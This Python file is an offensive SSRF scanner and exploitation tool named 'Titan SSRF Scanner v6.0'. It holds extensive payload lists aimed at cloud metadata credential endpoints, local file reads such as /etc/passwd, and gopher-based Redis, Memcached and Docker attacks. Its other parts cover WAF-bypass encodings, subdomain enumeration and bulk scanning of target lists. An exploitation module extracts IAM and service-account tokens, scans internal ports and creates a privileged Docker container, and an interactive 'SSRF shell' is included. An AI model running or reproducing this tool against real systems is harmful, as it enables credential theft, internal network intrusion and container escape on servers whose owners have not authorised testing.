#!/usr/bin/env python3
# serverv_titan.py — Titan SSRF Scanner v6.0
# Fully upgraded: 10x payloads, advanced WAF/CDN bypasses, 
# rich encoding engine, and next‑level exploitation.
# ------------------------------------------------------------------------------

import argparse, asyncio, aiohttp, base64, binascii, codecs, hashlib, html
import ipaddress, itertools, json, logging, os, random, re, socket, signal, string
import struct, sys, time, threading, urllib.parse, urllib3, uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import dataclass, field
from enum import Enum
from typing import List, Dict, Optional, Any, Tuple, Set, Callable
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, quote, unquote

import requests                     # for interactive shell / simple exploitation
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from selenium import webdriver
    from selenium.webdriver.firefox.options import Options
    from selenium.webdriver.firefox.service import Service
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    from selenium.common.exceptions import TimeoutException, WebDriverException
    WEBDRIVER_AVAILABLE = True
    try:
        from webdriver_manager.firefox import GeckoDriverManager
        WEBDRIVER_MANAGER_AVAILABLE = True
    except ImportError:
        WEBDRIVER_MANAGER_AVAILABLE = False
except ImportError:
    WEBDRIVER_AVAILABLE = False

try: import openai; OPENAI_AVAILABLE = True
except: OPENAI_AVAILABLE = False

# Terminal colors
GREEN = "\033[92m"; RED = "\033[91m"; YELLOW = "\033[93m"
BLUE = "\033[94m"; CYAN = "\033[96m"; RESET = "\033[0m"

# Global logging
logger = logging.getLogger("titan")
if not logger.handlers:
    h = logging.StreamHandler()
    h.setFormatter(logging.Formatter("%(asctime)s [%(levelname)s] %(message)s"))
    logger.addHandler(h)
    logger.setLevel(logging.WARNING)

VERBOSE = False
STOP_FLAG = threading.Event()
ENABLE_HTTP2 = False

# ──────────────────────────────────────────────────────────────────────
#  EXTENDED PAYLOAD DATABASES (10x more)
# ──────────────────────────────────────────────────────────────────────

# Basic internal IPs (expanded)
BASIC_PAYLOADS = [
    "http://127.0.0.1", "http://127.0.0.1:80", "http://127.0.0.1:443", "http://127.0.0.1:8080",
    "http://localhost", "http://localhost:80", "http://localhost:443", "http://0.0.0.0",
    "http://[::1]", "http://[::]:80", "http://127.127.127.127", "http://127.0.0.0",
    "http://10.0.0.1", "http://10.0.0.2", "http://172.16.0.1", "http://192.168.0.1",
    "http://169.254.169.254", "http://169.254.1.1", "http://0", "http://0.0.0.0:80",
    "http://2130706433", "http://0x7f000001", "http://017700000001",
    "http://127.1", "http://127.0.0.1.nip.io", "http://127.0.0.1.xip.io"
]

# Cloud metadata endpoints (all major providers)
CLOUD_METADATA = [
    # AWS
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key",
    # GCP
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "http://metadata.google.internal/computeMetadata/v1/instance/attributes/",
    # Azure
    "http://169.254.169.254/metadata/instance?api-version=2017-08-01",
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
    # DigitalOcean
    "http://169.254.169.254/metadata/v1.json",
    "http://169.254.169.254/metadata/v1/id",
    # Oracle Cloud
    "http://169.254.169.254/opc/v1/instance/",
    # Alibaba Cloud
    "http://100.100.100.200/latest/meta-data/",
    # Kubernetes / internal services
    "http://localhost:8001/api/v1/namespaces/kube-system/secrets",
    "http://kubernetes.default.svc.cluster.local",
    # OpenStack
    "http://169.254.169.254/openstack/latest/meta_data.json",
    # IBM Cloud
    "http://169.254.169.254/meta-data/",
    # Additional internal endpoints
    "http://metadata.tencentyun.com/latest/meta-data/",
    "http://100.100.100.200/latest/meta-data/instance-id",
    "http://fd00:ec2::254/latest/meta-data/",
    # Cloud SQL proxy / internal DBs
    "http://127.0.0.1:3306", "http://127.0.0.1:5432", "http://127.0.0.1:6379",
    "http://127.0.0.1:9200", "http://127.0.0.1:27017"
]

PROTOCOL_PAYLOADS = [
    "file:///etc/passwd", "file:///c:/windows/win.ini", "file:///proc/self/environ",
    "gopher://127.0.0.1:8080/_GET%20/flag%20HTTP/1.0%0A%0A",
    "dict://127.0.0.1:11211/stat", "ftp://127.0.0.1:21",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "data://text/plain;base64,SSBSRUFETVk=", "ssh://127.0.0.1:22",
    # Advanced protocols
    "gopher://127.0.0.1:6379/_INFO",                # Redis
    "gopher://127.0.0.1:11211/_stats",              # Memcached
    "gopher://127.0.0.1:9200/_cluster/health",      # Elasticsearch
    "gopher://127.0.0.1:27017/_",                   # MongoDB
    "dict://127.0.0.1:6379/info",                   # Redis via dict
    "file:///proc/self/cwd/server.py",
    "file:///var/run/docker.sock",
]

# Encoding / obfuscation payloads (we'll generate many on the fly as well)
ENCODING_VARIANTS = [
    # IP obfuscation
    "http://2130706433", "http://0x7f000001", "http://017700000001",
    "http://127.0.0.1/@evil.com", "http://evil.com@127.0.0.1",
    "http://127.0.0.1%2f@evil.com", "http://127.0.0%252e1",
    "http://[::1]/", "http://[::ffff:7f00:0001]/",
    # Mixed case / scheme tricks
    "HtTp://127.0.0.1", "HTTP://127.0.0.1/",
    # User/pass tricks
    "http://127.0.0.1%23@evil.com", "http://127.0.0.1%00@evil.com",
    "http://127.0.0.1%5c@evil.com", "http://127.0.0.1:80%23@evil.com",
    # URL shorteners / redirectors (if any)
    "http://bit.ly/1a2b3c4",  # placeholder
    # DNS rebinding domains
    "http://7f000001.nip.io", "http://127.0.0.1.nip.io",
    "http://localtest.me", "http://lvh.me", "http://127.0.0.1.xip.io",
    # IPv6
    "http://[0:0:0:0:0:ffff:127.0.0.1]/",
    # Dotless / alternative representations
    "http://127.0.0.1%2f..%2f..%2fetc/passwd",
    # Unicode / IDN
    "http://127.0.0.1\uff0e\uff15\uff10\uff10\uff10", # fullwidth dots/numbers
]

# WAF / CDN bypass headers (combined with payloads)
WAF_BYPASS_HEADERS = [
    "X-Forwarded-For", "X-Forwarded-Host", "X-Original-URL", "X-Rewrite-URL",
    "X-Real-IP", "X-WAP-Profile", "Origin", "Referer", "X-Client-IP",
    "X-Custom-IP-Authorization", "X-Forwarded", "Forwarded", "Host",
    "X-Overridden-Host", "X-ProxyUser-Ip", "Client-IP", "True-Client-IP",
    "Contact", "From", "X-Originating-IP", "X-HTTP-Host-Override",
    "X-Forwarded-Server", "X-Host", "X-Forwarded-Proto",
    "CF-Connecting-IP", "Fastly-Client-IP", "X-Azure-ClientIP",
    "X-Amz-Cf-Id", "X-Forwarded-For-Original",
]

# ──────────────────────────────────────────────────────────────────────
#  ADVANCED ENCODING & BYPASS GENERATORS
# ──────────────────────────────────────────────────────────────────────

def generate_ip_obfuscations(ip="127.0.0.1"):
    """Generate dozens of obfuscated IP representations."""
    obfs = []
    parts = list(map(int, ip.split('.')))
    # Decimal
    decimal = (parts[0]<<24) + (parts[1]<<16) + (parts[2]<<8) + parts[3]
    obfs.append(f"http://{decimal}")
    # Hex
    obfs.append(f"http://0x{decimal:08x}")
    # Octal
    obfs.append(f"http://0{oct(decimal)[2:]}")
    # Dotted hex/octal
    obfs.append(f"http://0x{parts[0]:02x}.0x{parts[1]:02x}.0x{parts[2]:02x}.0x{parts[3]:02x}")
    obfs.append(f"http://{oct(parts[0])}.{oct(parts[1])}.{oct(parts[2])}.{oct(parts[3])}")
    # Mixed
    obfs.append(f"http://{oct(parts[0])}.{parts[1]}.{parts[2]}.{parts[3]}")
    # IPv6 mapped
    obfs.append(f"http://[::ffff:{ip}]")
    obfs.append(f"http://[0:0:0:0:0:ffff:{ip}]")
    # With zero compression
    obfs.append(f"http://{parts[0]}.{parts[1]}.{parts[2]}.{parts[3]}")
    # Using CIDR / integer
    obfs.append(f"http://{ip}/@evil.com")
    return obfs

def generate_bypass_payloads(base_payload):
    """Apply common encoding/WAF bypass techniques to a URL."""
    bypasses = []
    # Double URL encoding
    bypasses.append(quote(quote(base_payload, safe=''), safe=''))
    # HTML entity encoding of host characters
    html_encoded = "".join(f"&#{ord(c)};" for c in base_payload)
    bypasses.append(html_encoded)
    # Unicode fullwidth characters
    unicode_full = base_payload.replace('.', '\uff0e').replace('0','\uff10').replace('1','\uff11')
    bypasses.append(unicode_full)
    # Use backslashes or %5c
    if 'http://127.0.0.1' in base_payload:
        bypasses.append(base_payload.replace('127.0.0.1', '127.0.0.1%5c'))
    # CRLF injection (if allowed)
    bypasses.append(base_payload + "%0d%0aX-Injected:%20true")
    # Long path tricks
    bypasses.append(base_payload + "/" + "a"*2000)
    # Use @ and # confusion
    bypasses.append(base_payload.replace("http://", "http://google.com:80#@"))
    # Append benign parameter
    bypasses.append(base_payload + "?x=1")
    return bypasses

# Combine all payloads into a massive list
ALL_SSRF_PAYLOADS = []
for p in BASIC_PAYLOADS:
    ALL_SSRF_PAYLOADS.append(("basic", p))
for p in CLOUD_METADATA:
    ALL_SSRF_PAYLOADS.append(("cloud_metadata", p))
for p in PROTOCOL_PAYLOADS:
    ALL_SSRF_PAYLOADS.append(("protocol", p))
for p in ENCODING_VARIANTS:
    ALL_SSRF_PAYLOADS.append(("encoding", p))

# Also add generated obfuscations
for ip_obf in generate_ip_obfuscations():
    ALL_SSRF_PAYLOADS.append(("ip_obfuscation", ip_obf))

# ──────────────────────────────────────────────────────────────────────
#  ASYNC HELPER (HTTP/2 CAPABLE)
# ──────────────────────────────────────────────────────────────────────
async def fetch_with_http2(session, method, url, **kwargs):
    if ENABLE_HTTP2 and url.startswith("https"):
        return await session.request(method, url, version=aiohttp.HttpVersion2, **kwargs)
    else:
        return await session.request(method, url, **kwargs)

# ──────────────────────────────────────────────────────────────────────
#  SUBDOMAIN DISCOVERY (ENHANCED)
# ──────────────────────────────────────────────────────────────────────
SUBDOMAIN_WORDLIST = [
    "www","api","admin","dev","test","staging","internal","vpn","mail",
    "dashboard","portal","cdn","static","m","ns","support","beta",
    "qa","sandbox","stage","prod","aws","gcp","azure","k8s","jenkins",
    "gitlab","confluence","jira","wiki","backup","cache","media","img",
    "assets","download","uploads","files","doc","help","status","monitor",
    "graphql","v1","v2","app","mobile","shop","store","auth","login",
    "account","profile","manage","control","panel","webmail","exchange",
    "remote","proxy","gateway","api-gateway","lb","ns1","ns2","dns",
    "ntp","ldap","radius","smtp","pop3","imap","grafana","prometheus",
    "kibana","elastic","kafka","zookeeper","redis","mysql","postgres",
    "mongo","rabbitmq","consul","etcd","spark","hadoop","hive","presto",
    "trino","airflow","metabase","superset","sonarqube","nexus",
    "artifactory","npm","pypi","docker","registry","kubelet","dashboard",
    "origin", "origin-www", "direct", "cms", "cpanel", "whm", "webdisk"
]

async def test_subdomain_async(session, sub, domain):
    for scheme in ["http", "https"]:
        try:
            full = f"{scheme}://{sub}.{domain}"
            resp = await fetch_with_http2(session, "GET", full, timeout=5, allow_redirects=False)
            async with resp:
                if resp.status < 500:
                    return full
        except:
            pass
    return None

async def discover_subdomains_async(domain):
    discovered = []
    connector = aiohttp.TCPConnector(ssl=False, force_close=True)
    async with aiohttp.ClientSession(connector=connector) as session:
        tasks = [test_subdomain_async(session, sub, domain) for sub in SUBDOMAIN_WORDLIST]
        results = await asyncio.gather(*tasks)
        for res in results:
            if res:
                discovered.append(res)
    return discovered

# ──────────────────────────────────────────────────────────────────────
#  EVIDENCE ANALYSIS (KEPT)
# ──────────────────────────────────────────────────────────────────────
HIGH_CONFIDENCE_PATTERNS = [re.compile(p, re.IGNORECASE) for p in [
    r'root:x:0:0:', r'daemon:x:1:1:', r'bin:x:2:2:',
    r'-----BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY-----',
    r'ami\-id\s*:\s*ami\-', r'instance\-id\s*:\s*i\-',
    r'"AccessKeyId"\s*:\s*"AKIA', r'"SecretAccessKey"\s*:\s*',
    r'"Token"\s*:\s*"', r'"project_id"\s*:\s*"', r'"vmId"\s*:\s*"',
    r'"ca\.crt"\s*:\s*"', r'"token"\s*:\s*"eyJ', r'USER=\w+', r'HOME=/',
    r'"password"\s*:\s*"', r'"privateKey"\s*:\s*"',
    r'connect\s+socket', r'mysql://', r'DATABASE_URL=',
]]

def contains_ssrf_evidence(response_text, baseline=None):
    if not response_text:
        return False, None
    for pat in HIGH_CONFIDENCE_PATTERNS:
        m = pat.search(response_text)
        if m:
            if baseline and pat.search(baseline):
                continue
            return True, m.group(0)
    return False, None

# ──────────────────────────────────────────────────────────────────────
#  BROWSER SESSION (ADAPTED)
# ──────────────────────────────────────────────────────────────────────
class BrowserSession:
    def __init__(self, headless=True):
        if not WEBDRIVER_AVAILABLE:
            raise RuntimeError("Selenium not installed.")
        self.options = Options()
        if headless:
            self.options.add_argument("--headless")
        self.options.set_preference("network.dns.disablePrefetch", True)
        if WEBDRIVER_MANAGER_AVAILABLE:
            try:
                service = Service(GeckoDriverManager().install())
            except:
                service = Service()
        else:
            service = Service()
        self.driver = webdriver.Firefox(service=service, options=self.options)
        self.driver.set_page_load_timeout(15)

    def get_page(self, url, wait=3):
        try:
            self.driver.get(url)
            WebDriverWait(self.driver, wait).until(EC.presence_of_element_located((By.TAG_NAME, "body")))
            return self.driver.page_source
        except:
            return None

    def is_page_live(self, url):
        src = self.get_page(url, 2)
        if not src: return False
        low = src.lower()
        if any(x in low for x in ["not found", "404", "page not found", "error 404"]):
            return False
        return len(src) > 200

    def discover_subdomains_browser(self, domain, candidates):
        live = []
        for url in candidates:
            if self.is_page_live(url):
                live.append(url)
                print(f"{GREEN}[+] Browser live: {url}{RESET}")
        return live

    def discover_params(self, url):
        src = self.get_page(url)
        if not src: return ["url","dest","redirect","path","file"]
        params = set()
        try:
            for a in self.driver.find_elements(By.TAG_NAME, "a"):
                href = a.get_attribute("href")
                if href:
                    parsed = urlparse(href)
                    params.update(parse_qs(parsed.query).keys())
            for form in self.driver.find_elements(By.TAG_NAME, "form"):
                action = form.get_attribute("action")
                if action:
                    parsed = urlparse(action)
                    params.update(parse_qs(parsed.query).keys())
                for inp in form.find_elements(By.TAG_NAME, "input"):
                    name = inp.get_attribute("name")
                    if name: params.add(name)
        except:
            pass
        common = {"url","dest","redirect","next","path","file","page","target","uri",
                  "host","source","proxy","domain","callback","image","img","download"}
        params.update(common)
        return list(params)

    def test_ssrf(self, target_url, params):
        vulns = []
        baseline = self.get_page(target_url)
        parsed = urlparse(target_url)
        base_qs = parse_qs(parsed.query) if parsed.query else {}
        for param in params:
            for ptype, payload in ALL_SSRF_PAYLOADS:
                qs = base_qs.copy()
                qs[param] = [payload]
                test_url = urlunparse(parsed._replace(query=urlencode(qs, doseq=True)))
                src = self.get_page(test_url, 2)
                if not src: continue
                is_v, ev = contains_ssrf_evidence(src, baseline)
                if is_v:
                    print(f"{RED}[!] Browser SSRF: {param} -> {payload}{RESET}")
                    vulns.append((param, payload, ev))
        return vulns

    def inject_single(self, target_url, param, payload):
        parsed = urlparse(target_url)
        qs = parse_qs(parsed.query) if parsed.query else {}
        qs[param] = [payload]
        test_url = urlunparse(parsed._replace(query=urlencode(qs, doseq=True)))
        return self.get_page(test_url)

    def close(self):
        try:
            self.driver.quit()
        except:
            pass

# ──────────────────────────────────────────────────────────────────────
#  MAIN SSRF SCANNER (with all new features)
# ──────────────────────────────────────────────────────────────────────
def run_single_target(target_url, args):
    all_vulns = []
    parsed = urlparse(target_url)
    domain = parsed.netloc.split(':')[0]

    candidates = []
    if not args.no_subdomain:
        print(f"{BLUE}[*] Subdomain discovery (HTTP & HTTPS)...{RESET}")
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        candidates = loop.run_until_complete(discover_subdomains_async(domain))
        loop.close()
        print(f"{BLUE}[*] Found {len(candidates)} candidates.{RESET}")

    if args.browser and WEBDRIVER_AVAILABLE:
        browser = BrowserSession(headless=not args.browser_visible)
        try:
            verified = browser.discover_subdomains_browser(domain, candidates)
            targets = [target_url] + verified
            for t in targets:
                print(f"\n{BLUE}[*] === Browser testing {t} ==={RESET}")
                params = browser.discover_params(t)
                if not params:
                    params = ["url","dest","redirect","path","file"]
                print(f"{BLUE}[*] Parameters: {params}{RESET}")
                found = browser.test_ssrf(t, params)
                all_vulns.extend(found)
                if found and args.exploit:
                    ex = SSRFExploiter(found[0][0], t, driver=browser)
                    _run_exploits(ex)
        finally:
            browser.close()
    else:
        targets = [target_url]

    # Async engine with all advanced bypasses and encodings
    if args.async_engine or not args.browser:
        print(f"{BLUE}[*] Async engine testing with advanced payloads & bypasses...{RESET}")
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        asyncio_runner = AsyncSSRFScanner(args)
        for target in targets:
            async_vulns = loop.run_until_complete(asyncio_runner.scan_target(target))
            all_vulns.extend(async_vulns)
            if async_vulns and args.exploit:
                vt, param, payload, reason = async_vulns[0]
                ex = SSRFExploiter(param, target)
                _run_exploits(ex)
        loop.close()

    if args.output:
        with open(args.output, "w") as f:
            json.dump({"target":target_url, "vulns":[list(v) for v in all_vulns]}, f)
    return all_vulns

# ──────────────────────────────────────────────────────────────────────
#  EXTREME ASYNC SSRF SCANNER (with WAF/CDN bypasses, encoding)
# ──────────────────────────────────────────────────────────────────────
class AsyncSSRFScanner:
    def __init__(self, args):
        self.args = args
        self.timeout = aiohttp.ClientTimeout(total=15)
        self.semaphore = asyncio.Semaphore(10)

    async def scan_target(self, url):
        vulns = []
        connector = aiohttp.TCPConnector(ssl=False, force_close=True)
        async with aiohttp.ClientSession(connector=connector, timeout=self.timeout) as session:
            baseline_text = None
            try:
                resp = await fetch_with_http2(session, "GET", url, timeout=8)
                async with resp:
                    baseline_text = await resp.text()
            except:
                pass

            tasks = []
            params = await self._discover_params(session, url)
            if not params:
                params = ["url","dest","redirect","path","file"]

            # 1. Standard query parameter injection with ALL payloads
            for param in params:
                for ptype, payload in ALL_SSRF_PAYLOADS:
                    tasks.append(self._test_query(session, url, param, payload, baseline_text))

            # 2. Header injection with WAF bypass headers + payloads
            for header in WAF_BYPASS_HEADERS:
                for ptype, payload in random.sample(ALL_SSRF_PAYLOADS, min(3, len(ALL_SSRF_PAYLOADS))):
                    tasks.append(self._test_header(session, url, header, payload, baseline_text))

            # 3. Path injection with payloads
            for ptype, payload in random.sample(ALL_SSRF_PAYLOADS, 10):
                tasks.append(self._test_path(session, url, payload, baseline_text))

            # 4. Advanced bypass: test dynamically encoded variants of top payloads
            top_payloads = random.sample(ALL_SSRF_PAYLOADS, 5)
            for ptype, payload in top_payloads:
                for bypass_payload in generate_bypass_payloads(payload):
                    tasks.append(self._test_query(session, url, params[0], bypass_payload, baseline_text))

            results = await asyncio.gather(*tasks, return_exceptions=True)
            for res in results:
                if isinstance(res, tuple) and len(res) >= 2:
                    vulns.append(res)
        return vulns

    async def _discover_params(self, session, url):
        try:
            resp = await fetch_with_http2(session, "GET", url, timeout=5)
            async with resp:
                text = await resp.text()
                found = set()
                for match in re.finditer(r'https?://[^\s"\'<>]+', text):
                    u = match.group(0)
                    if '?' in u:
                        parsed = urlparse(u)
                        if parsed.query:
                            found.update(parse_qs(parsed.query).keys())
                found.update(["url","dest","redirect","next","path","file","page","target","uri",
                              "host","source","proxy","domain","callback","image","img","download"])
                return list(found)
        except:
            return ["url","dest","redirect","path","file"]

    async def _test_query(self, session, url, param, payload, baseline):
        try:
            parsed = urlparse(url)
            qs = parse_qs(parsed.query) if parsed.query else {}
            qs[param] = [payload]
            test_url = urlunparse(parsed._replace(query=urlencode(qs, doseq=True)))
            resp = await fetch_with_http2(session, "GET", test_url, timeout=8, allow_redirects=True)
            async with resp:
                text = await resp.text()
                is_v, ev = contains_ssrf_evidence(text, baseline)
                if is_v:
                    return ("query", param, payload, ev)
        except:
            pass
        return None

    async def _test_header(self, session, url, header, payload, baseline):
        try:
            headers = {header: payload}
            resp = await fetch_with_http2(session, "GET", url, headers=headers, timeout=8, allow_redirects=True)
            async with resp:
                text = await resp.text()
                is_v, ev = contains_ssrf_evidence(text, baseline)
                if is_v:
                    return ("header", f"{header}:{payload}", payload, ev)
        except:
            pass
        return None

    async def _test_path(self, session, url, payload, baseline):
        try:
            test_url = url.rstrip('/') + '/' + quote(payload)
            resp = await fetch_with_http2(session, "GET", test_url, timeout=8, allow_redirects=True)
            async with resp:
                text = await resp.text()
                is_v, ev = contains_ssrf_evidence(text, baseline)
                if is_v:
                    return ("path", payload, ev)
        except:
            pass
        return None

# ──────────────────────────────────────────────────────────────────────
#  ULTRA‑ADVANCED EXPLOITATION MODULE
# ──────────────────────────────────────────────────────────────────────
class SSRFExploiter:
    def __init__(self, param, target_url, driver=None):
        self.param = param
        self.target_url = target_url
        self.driver = driver

    def _inject(self, payload, method="GET", headers=None):
        if self.driver:
            return self.driver.inject_single(self.target_url, self.param, payload)
        else:
            parsed = urlparse(self.target_url)
            qs = parse_qs(parsed.query) if parsed.query else {}
            qs[self.param] = [payload]
            test_url = urlunparse(parsed._replace(query=urlencode(qs, doseq=True)))
            try:
                if method.upper() == "GET":
                    r = requests.get(test_url, timeout=8, verify=False, headers=headers)
                else:
                    r = requests.post(test_url, timeout=8, verify=False, headers=headers)
                return r.text
            except:
                return None

    def read_file(self, path="/etc/passwd"):
        return self._inject(f"file://{path}")

    def cloud_metadata(self):
        results = {}
        endpoints = {
            "aws_ami": "http://169.254.169.254/latest/meta-data/ami-id",
            "aws_iam": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "gcp_token": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
            "azure_subscription": "http://169.254.169.254/metadata/instance?api-version=2020-09-01",
            "digitalocean_token": "http://169.254.169.254/metadata/v1.json",
            "oracle_user_data": "http://169.254.169.254/opc/v1/instance/",
            "alibaba_private_ip": "http://100.100.100.200/latest/meta-data/private-ipv4",
            "kubernetes_token": "http://localhost:8001/api/v1/namespaces/kube-system/secrets",
            "docker_info": "http://127.0.0.1:2375/containers/json",
            "elasticsearch_cluster": "http://127.0.0.1:9200/_cluster/health",
            "redis_info": "http://127.0.0.1:6379/INFO",
        }
        for name, url in endpoints.items():
            resp = self._inject(url)
            if resp and len(resp) > 10:
                results[name] = resp[:500]
        return results

    def scan_internal_ports(self, host="127.0.0.1", ports=[22,80,443,3306,5432,6379,9200]):
        open_ports = []
        for port in ports:
            resp = self._inject(f"http://{host}:{port}/")
            if resp and "Connection refused" not in resp and "timeout" not in resp.lower():
                open_ports.append(port)
        return open_ports

    def exploit_redis(self, redis_cmd="INFO"):
        gopher = f"gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0a{redis_cmd.upper()}%0d%0a"
        return self._inject(gopher)

    def exploit_memcached(self):
        payload = "gopher://127.0.0.1:11211/_stats%0d%0a"
        return self._inject(payload)

    def exploit_docker(self):
        payload = ("gopher://127.0.0.1:2375/_POST%20/containers/create%20HTTP/1.1%0d%0a"
                   "Host:%20127.0.0.1%0d%0aContent-Type:%20application/json%0d%0a"
                   "Content-Length:%20133%0d%0a%0d%0a"
                   '{"Image":"alpine","Cmd":["touch","/tmp/pwned"],"HostConfig":{"Privileged":true}}%0d%0a')
        return self._inject(payload)

def _run_exploits(ex):
    print(f"{YELLOW}[!] Running ultra exploitation modules...{RESET}")
    # File read
    passwd = ex.read_file()
    if passwd and "root:" in passwd:
        print(f"{GREEN}[+] /etc/passwd: {passwd[:300]}{RESET}")
    # Cloud meta
    cloud = ex.cloud_metadata()
    for k,v in cloud.items():
        if v:
            print(f"{GREEN}[+] Cloud {k}: {v[:300]}{RESET}")
    # Port scan
    ports = ex.scan_internal_ports()
    if ports:
        print(f"{RED}[!] Open internal ports: {ports}{RESET}")
    # Redis
    redis_data = ex.exploit_redis("CONFIG GET *")
    if redis_data and "redis_version" in redis_data:
        print(f"{GREEN}[+] Redis accessible: {redis_data[:200]}{RESET}")
    # Docker
    docker_resp = ex.exploit_docker()
    if docker_resp and '"Id"' in docker_resp:
        print(f"{RED}[!] Docker escape possible: {docker_resp[:200]}{RESET}")

# ──────────────────────────────────────────────────────────────────────
#  INTERACTIVE SHELL (unchanged but works)
# ──────────────────────────────────────────────────────────────────────
def interactive_shell(url, param, browser=None):
    print(f"{GREEN}[+] SSRF Shell on {url} param={param}{RESET}")
    while True:
        try:
            cmd = input("ssrf> ").strip()
            if cmd.lower() in ("exit","quit"): break
            if browser:
                resp = browser.inject_single(url, param, cmd)
            else:
                parsed = urlparse(url)
                qs = parse_qs(parsed.query) if parsed.query else {}
                qs[param] = [cmd]
                test_url = urlunparse(parsed._replace(query=urlencode(qs, doseq=True)))
                r = requests.get(test_url, timeout=8, verify=False)
                resp = r.text
            if resp:
                print(f"{BLUE}{resp[:500]}{RESET}")
            else:
                print(f"{RED}No response.{RESET}")
        except KeyboardInterrupt:
            break

# ──────────────────────────────────────────────────────────────────────
#  COMMAND LINE & MAIN
# ──────────────────────────────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(description="Titan SSRF Scanner v6.0 – Advanced SSRF Tool")
    parser.add_argument("-u","--url", help="Single target URL")
    parser.add_argument("-f","--file", help="File with target URLs (bulk)")
    parser.add_argument("--browser", action="store_true", help="Enable browser discovery")
    parser.add_argument("--browser-visible", action="store_true")
    parser.add_argument("--no-subdomain", action="store_true", help="Skip subdomain enumeration")
    parser.add_argument("--async-engine", action="store_true", help="Use async injection engine")
    parser.add_argument("--exploit", action="store_true", help="Run exploitation modules")
    parser.add_argument("--interactive", action="store_true", help="Drop into interactive SSRF shell")
    parser.add_argument("--http2", action="store_true", help="Enable HTTP/2 requests")
    parser.add_argument("-o","--output", help="Save report to JSON")
    parser.add_argument("-v","--verbose", action="store_true")
    parser.add_argument("--threads", type=int, default=20)
    args = parser.parse_args()

    global VERBOSE, ENABLE_HTTP2
    VERBOSE = args.verbose
    if VERBOSE:
        logger.setLevel(logging.DEBUG)
    ENABLE_HTTP2 = args.http2

    signal.signal(signal.SIGINT, lambda s,f: sys.exit(0))

    if args.file:
        with open(args.file) as f:
            targets = [l.strip() for l in f if l.strip() and not l.startswith('#')]
        with ThreadPoolExecutor(max_workers=args.threads) as executor:
            futures = {executor.submit(run_single_target, url, args): url for url in targets}
            for fut in as_completed(futures):
                url = futures[fut]
                try:
                    vulns = fut.result()
                    print(f"{RED}[!] {url}: {len(vulns)} SSRF issues{RESET}")
                except Exception as e:
                    print(f"{RED}[-] {url} failed: {e}{RESET}")
    elif args.url:
        vulns = run_single_target(args.url, args)
        if vulns:
            print(f"{RED}[!] Total: {len(vulns)} SSRF vulnerabilities{RESET}")
        else:
            print(f"{GREEN}[+] No SSRF found.{RESET}")
    else:
        parser.print_help()

if __name__ == "__main__":
    main()